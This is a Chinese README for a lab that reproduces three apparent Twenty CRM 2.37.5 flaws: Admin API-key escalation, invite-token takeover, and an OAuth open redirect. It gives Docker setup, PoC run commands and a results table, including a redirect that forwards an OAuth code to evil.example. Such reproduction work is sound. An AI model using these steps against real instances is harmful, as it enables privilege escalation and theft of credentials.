# Twenty CRM 2.37.5 漏洞复现环境（CVE-2026-161340 / CVE-2026-137584 / CVE-2026-82274）

单容器 Docker 环境：上游 Twenty CRM **v2.37.5** 服务端（镜像 `twenty:2.37.5`，运行代码未改动）
+ 容器内 PostgreSQL 18 + Redis 8 + Twenty worker。用于复现：

- **CVE-2026-161340**（种子）：`ApiKeyResolver` 仅校验 `API_KEYS_AND_WEBHOOKS`，只持该权限的工作区成员
  可通过 `createApiKey(roleId=Admin)` / `assignRoleToApiKey` 铸造或改绑 Admin 角色 API key → 提权；
- **CVE-2026-137584**（扩展候选）：`IS_MULTIWORKSPACE_ENABLED=true` 时 `signUp` 泄露待处理邀请的
  `personalInviteToken`，未认证攻击者按被邀请邮箱注册并接管邀请（Admin）；
- **CVE-2026-82274**（扩展候选）：`IS_MULTIWORKSPACE_ENABLED=false` 时
  `GET /auth/oauth-propagator/callback` 的 `state` 被当作跳转 URL，开放重定向（并把 OAuth `code` 转发到外部主机）。

> 安全声明：镜像内含**弱默认口令**（PostgreSQL `twenty/twenty`、固定演示 `APP_SECRET`），**严禁暴露公网或
> 不可信网络**。启动时请把端口绑到回环：`-p 127.0.0.1:<宿主端口>:3000`（不要用 `-P` 直接对外发布）。

## 1. 导入镜像

```bash
# 外部 tar 在交付目录之外的 tar 目录（交付人指定；本机为 /home/wsl/chat/docker_tar/）：
#   twenty-2.37.5.tar（校验和以 MANIFEST.json 的 image.tar_sha256 / image.tar_bytes 为准）
sha256sum twenty-2.37.5.tar   # 应为 96519895bc545f7b2ffdd516abb0133d94bed6444065d39d118e334dd85cf766
docker load -i twenty-2.37.5.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'twenty:2.37.5$' | head -1)
echo "$IMG"   # 镜像 ID 见 MANIFEST.json 的 image.digest
```

- 交付镜像 digest：`sha256:44d59625311121e7648cc94c2fbeacde85326c17da88a3bf60bd0eca7e8d0645`
- 交付镜像 tar：`twenty-2.37.5.tar`（在交付目录之外），`tar_sha256=96519895bc545f7b2ffdd516abb0133d94bed6444065d39d118e334dd85cf766`，
  `tar_bytes=1058488832`

## 2. 启动环境

```bash
# 默认配置（IS_MULTIWORKSPACE_ENABLED=true）—— CVE-2026-161340 与 CVE-2026-137584 用
docker run -d --name twenty-repro -p 127.0.0.1:13375:3000 "$IMG"
# 单工作区模式（IS_MULTIWORKSPACE_ENABLED=false）—— CVE-2026-82274 用（同一镜像，仅覆盖一个环境变量）
docker run -d --name twenty-repro-mw0 -p 127.0.0.1:13376:3000 -e IS_MULTIWORKSPACE_ENABLED=false "$IMG"

# 查端口（若用 -p 0 或 -P 让 Docker 分配随机端口；-P 会发布到所有网卡，仅限隔离实验机）
docker port twenty-repro 3000/tcp

# 等就绪（首启要初始化数据库并跑迁移，约 70–120 秒；/healthz 返回 200 即可）
until curl -sf http://127.0.0.1:13375/healthz; do sleep 2; done
```

- `-P` 每次会重新分配宿主端口，用 `docker port <容器名> 3000/tcp` 现查；推荐显式 `-p 127.0.0.1:<端口>:3000`。
- 首次启动流程：容器内 `initdb` → 起 PostgreSQL/Redis → 走上游 `entrypoint.sh`
  （`database:init:prod` + `upgrade`）→ 起 server（`node dist/main`）与 worker
  （`node dist/queue-worker/queue-worker`），server/worker 以 uid 1000 运行。
- 容器内日志：`/var/log/twenty-server.log`、`/var/log/twenty-worker.log`、`/var/log/twenty-pg.log`、
  `/var/log/twenty-redis.log`。

## 3. 环境变量（默认值，全部可在 `docker run -e` 覆盖）

| 变量 | 默认值 | 说明 |
|---|---|---|
| `IS_EMAIL_VERIFICATION_REQUIRED` | `false` | 上游自托管默认；CVE-2026-161340 / CVE-2026-137584 的前提条件 |
| `IS_MULTIWORKSPACE_ENABLED` | `true` | **CVE-2026-137584 需要 true**（多工作区才返回 `availableWorkspaces`）；**CVE-2026-82274 需要 false**（单工作区时域名校验恒通过）；CVE-2026-161340 两种都成立 |
| `IS_WORKSPACE_CREATION_LIMITED_TO_SERVER_ADMINS` | `false` | 上游默认 `true`；设为 `false` 便于同一实例重复跑 PoC（注意单工作区模式下第二个工作区仍建不了） |
| `EMAIL_DRIVER` | `LOGGER` | 不发真实邮件（邀请只写日志） |
| `IS_BILLING_ENABLED` | `false` | 上游默认 |
| `SERVER_URL` | `http://localhost:3000` | 服务端生成链接用 |
| `PG_DATABASE_URL` | `postgres://twenty:twenty@127.0.0.1:5432/default` | 容器内 PostgreSQL，弱默认口令 |
| `REDIS_URL` | `redis://127.0.0.1:6379` | 容器内 Redis |
| `APP_SECRET` | `twenty-repro-app-secret-0123456789abcdef0123456789abcdef` | 固定演示值，**不用于生产** |
| `NODE_PORT` | `3000` | 服务端口 |

## 4. 一键验证 / 复现

```bash
# 健康检查
curl -s http://127.0.0.1:13375/healthz    # {"status":"ok",...}

# CVE-2026-161340（默认配置容器，端口 13375）
python3 poc/cve-2026-161340.py --target http://127.0.0.1:13375
# 末行：REPRO_VERDICT: PASS ...

# CVE-2026-137584（默认配置容器，端口 13375）
python3 poc/cve-2026-137584.py --target http://127.0.0.1:13375

# CVE-2026-82274（单工作区容器，端口 13376）
python3 poc/cve-2026-82274.py --target http://127.0.0.1:13376

# 抓包 + 判读 + 回写 MANIFEST（证据 nonce 绑定；--force 覆盖旧 pcap）
bash <vul-kit>/scripts/repro-verify.sh poc/cve-2026-161340.py --target http://127.0.0.1:13375 \
     --cve CVE-2026-161340 --capture-port 13375 --update-manifest
bash <vul-kit>/scripts/repro-verify.sh poc/cve-2026-137584.py --target http://127.0.0.1:13375 \
     --cve CVE-2026-137584 --capture-port 13375 --update-manifest
bash <vul-kit>/scripts/repro-verify.sh poc/cve-2026-82274.py --target http://127.0.0.1:13376 \
     --cve CVE-2026-82274 --capture-port 13376 --update-manifest
```

三个 PoC 都自建测试账号/工作区（邮箱与子域名由 nonce 派生，无需预置账号、无需真实邮件），所有请求走
`POST /metadata`（以及 CVE-2026-161340 的 `POST /graphql`），并带 `X-Repro-Nonce` 头（抓包 nonce 校验用）。

- **CVE-2026-82274 的单工作区限制**：单工作区模式下实例只能有一个工作区；第一次跑 PoC 会在空库上建好该
  工作区并触发跳转；之后 `signUp`（无工作区）会返回 `New workspace setup is disabled`，PoC 会自动跳过建库
  步骤、直接对已存在的默认工作区触发并照样 PASS（已实测）。要完全重跑「建库+触发」全流程，重建容器即可
  （`docker rm -f twenty-repro-mw0` 后重新 `docker run`）。

## 5. 已知现象（不是坏了）

- **首启慢**：约 70–120 秒（数据库初始化 + 迁移 + NestJS 启动）。期间 `/healthz` 连不上属正常。
- **GraphQL 权限拒绝也返回 HTTP 200**：要看 body 的 `errors[].extensions.code=FORBIDDEN` /
  `subCode=PERMISSION_DENIED`，不能只看 HTTP 状态码。
- **CVE-2026-82274 的 `state` 必须 URL 编码**：`GET /auth/oauth-propagator/callback?state=<urlencode(URL)>&code=<code>`；
  缺 `state` / 缺 `code` / `state` 不是合法 URL 都返回 400（PoC 里的对照）。
- **`IS_MULTIWORKSPACE_ENABLED=true` 时同一个 callback 会 403**：`{"message":"evil.example is not a valid Twenty domain"}`；
  `false` 时才 302 跳到外部主机（NVD 描述的条件）。
- **重复运行**：每次运行都会在容器内 DB 新建用户/工作区（默认多工作区配置下）；重建容器即清空。
- **邮件**：`EMAIL_DRIVER=LOGGER`，邀请邮件只打日志、不投递；本流程不需要邮件。
- **`updateWorkspace` 不接受 API key**：2.37.5 会返回 `This endpoint requires a user context. API keys are not supported.`
  （所以 CVE-2026-161340 的「改工作区设置」用 DATA_MODEL 的 `createOneObject` 与 ROLES 的 `createOneRole` 举证）。

## 6. 这个环境不展示什么（边界）

- CVE-2026-161340：不覆盖 REST `POST /api-key` 路径（同一修复提交也改了该 controller）；不演示
  `updateWorkspace`（见上）；修复版本（2.38.0+）动态对照未随交付运行，仅静态核对修复提交与 2.73.0 构建产物。
- CVE-2026-137584：仅多工作区模式（`IS_MULTIWORKSPACE_ENABLED=true`）；单工作区模式不适用；修复版本
  （2.50.0+）动态对照未运行（静态依据 NVD 参考的修复提交）。
- CVE-2026-82274：仅单工作区模式（`IS_MULTIWORKSPACE_ENABLED=false`），默认配置下域名校验会 403；
  修复版本（2.73.0+）动态对照未运行；不覆盖真实 OAuth 授权流程（PoC 用任意 `code` 值证明跳转与转发）。
- 不覆盖：SSO/OAuth 登录、2FA、前端 UI、ClickHouse、预装应用安装与 SDK 生成；worker 队列里的非认证类
  后台任务可能只排队不落地。

## 7. 镜像瘦身审计摘要

- `slimming.profile = repro-rebuild`
- `before_bytes = 1190419732`（构建后未瘦身的镜像）→ `after_bytes = 987211058`（瘦身后，约省 203 MB / 17%）
- `methods = ["drop-sourcemaps", "export-import-squash"]`：删除 `/app` 下全部 `*.map` source map（约 236 MB，
  不影响运行时），并用 `docker export` + `docker import` 压成单层保留全部文件属主与配置（entrypoint/env/expose）；
  上游 `dist/*.js` 运行代码与数据库迁移文件均未改动。
- `verified_digest = sha256:44d59625311121e7648cc94c2fbeacde85326c17da88a3bf60bd0eca7e8d0645`

## 8. 交付物

- `MANIFEST.json` —— 交付契约（镜像 digest、tar 校验和、3 条 CVE 条目、nonce、slimming）
- `REPORT-CVE-2026-161340.md` / `REPORT-CVE-2026-137584.md` / `REPORT-CVE-2026-82274.md` —— 复现报告
- `poc/cve-2026-161340.py` / `poc/cve-2026-137584.py` / `poc/cve-2026-82274.py` —— PoC
- `evidence/CVE-*.pcap` + `SHA256SUMS` + `MAP.tsv` —— 抓包证据（nonce 绑定）
- `docs/CVE-2026-161340-nvd-candidates.md` —— 扩展检索候选与复现结果
- 外部 tar：交付目录之外的 tar 目录中的 `twenty-2.37.5.tar`（校验和见 `MANIFEST.json`）
- 构建脚本与工作产物（Dockerfile、`start-twenty.sh`、slim 脚本、检索 JSON 等）不在交付目录，
  归档在兄弟目录 `../twenty_2.37.5_build/`（可逆）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-161340 | PASS | 888 | evidence/CVE-2026-161340.pcap | poc/cve-2026-161340.py | REPORT-CVE-2026-161340.md | member role with only API_KEYS_AND_WEBHOOKS created Admin-bound API key c3b6e7b6-2813-4af5-8e0f-6bcf51b82e7d via createApiKey and rebound scoped key 54545ec9-080a-44d8-9217-a9af2f02faf5 to Admin via assignRoleToApiKey; API key token passed ROLES (getRoles/createOneRole), DATA_MODEL (createOneObject) and read/created 6 companies in workspace 2612afd5-6fb4-40d9-9312-c88153d1dc97; member/own-role-key/Member-role controls denied |
| CVE-2026-137584 | PASS | 398 | evidence/CVE-2026-137584.pcap | poc/cve-2026-137584.py | REPORT-CVE-2026-137584.md | unauthenticated signUp of invited email leaked personalInviteToken (86d4a1963a838d...; same value also in signIn and currentUser.availableWorkspaces); signUpInWorkspace with the leaked token joined workspace 509ec7c8-7b77-4591-a3ac-0d0688b32bde as Admin (a9f0391b-15d5-475e-875c-790afea5534a); owner member list confirms; outsider controls denied |
| CVE-2026-82274 | PASS | 176 | evidence/CVE-2026-82274.pcap | poc/cve-2026-82274.py | REPORT-CVE-2026-82274.md | unauthenticated GET /auth/oauth-propagator/callback with state=https://evil.example/oauth-cb?keep=1 returned HTTP 302 Location=https://evil.example/oauth-cb?keep=1&code=code-158288ecc491&state=https%3A%2F%2Fevil.example%2Foauth-cb%3Fkeep%3D1 forwarding code=code-158288ecc491 to evil.example in single-workspace mode (IS_MULTIWORKSPACE_ENABLED=false, workspace 2d7f8879-72d4-433f-93f0-4d5d4cbb2afe); missing/invalid params -> 400 |

总计 3 条：PASS=3 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
